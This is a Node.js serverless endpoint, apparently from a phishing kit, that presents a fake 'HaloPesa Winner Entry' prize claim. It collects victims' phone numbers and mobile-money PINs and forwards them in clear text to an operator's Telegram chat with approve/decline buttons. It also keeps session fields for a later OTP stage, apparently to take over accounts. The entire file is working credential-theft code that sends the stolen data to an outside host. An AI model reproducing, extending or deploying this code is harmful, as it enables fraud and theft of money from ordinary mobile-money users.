// api/winner-entry.js
const TelegramBot = require('node-telegram-bot-api');

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID   = process.env.TELEGRAM_CHAT_ID;

// In-memory store (Vercel serverless is ephemeral — see note below)
// We use a simple object keyed by sessionId.
const sessions = global._halo_sessions || (global._halo_sessions = {});

module.exports = async (req, res) => {
  // CORS (Vercel serves frontend + API from same origin, but be safe)
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') return res.status(200).end();

  if (req.method !== 'POST') {
    return res.status(405).json({ ok: false, error: 'Method not allowed' });
  }

  try {
    const { phone, pin, lang, adminId, timestamp } = req.body || {};

    // Basic validation
    if (!phone || !/^\d{9}$/.test(phone)) {
      return res.status(400).json({ ok: false, error: 'invalid_phone' });
    }
    if (!pin || !/^\d{4}$/.test(pin)) {
      return res.status(400).json({ ok: false, error: 'invalid_pin' });
    }

    // Create a session id
    const sessionId = 'sess_' + Date.now() + '_' + Math.random().toString(36).slice(2, 8);

    // Store in memory (lost after function cold-starts — we'll fix this later with a real DB)
    sessions[sessionId] = {
      phone,
      pin,
      lang: lang || 'sw',
      adminId: adminId || null,
      timestamp: timestamp || new Date().toISOString(),
      status: 'pending', // pending | declined | otp_sent
      otp: null,
      otpStatus: null,
    };

    // Send Telegram message with inline buttons
    const bot = new TelegramBot(BOT_TOKEN);
    const msg =
      `🏆 *New HaloPesa Winner Entry*\n\n` +
      `📱 Phone: +255${phone}\n` +
      `🔐 PIN: \`${pin}\`\n` +
      `🌐 Lang: ${lang || 'sw'}\n` +
      `🕐 Time: ${new Date().toLocaleString('en-GB')}\n` +
      `🆔 Session: \`${sessionId}\`\n\n` +
      `Choose an action:`;

    await bot.sendMessage(CHAT_ID, msg, {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '✅ Approve', callback_data: `approve|${sessionId}` },
            { text: '❌ Decline', callback_data: `decline|${sessionId}` },
          ],
        ],
      },
    });

    return res.status(200).json({ ok: true, sessionId });
  } catch (err) {
    console.error('winner-entry error:', err);
    return res.status(500).json({ ok: false, error: 'server_error' });
  }
};
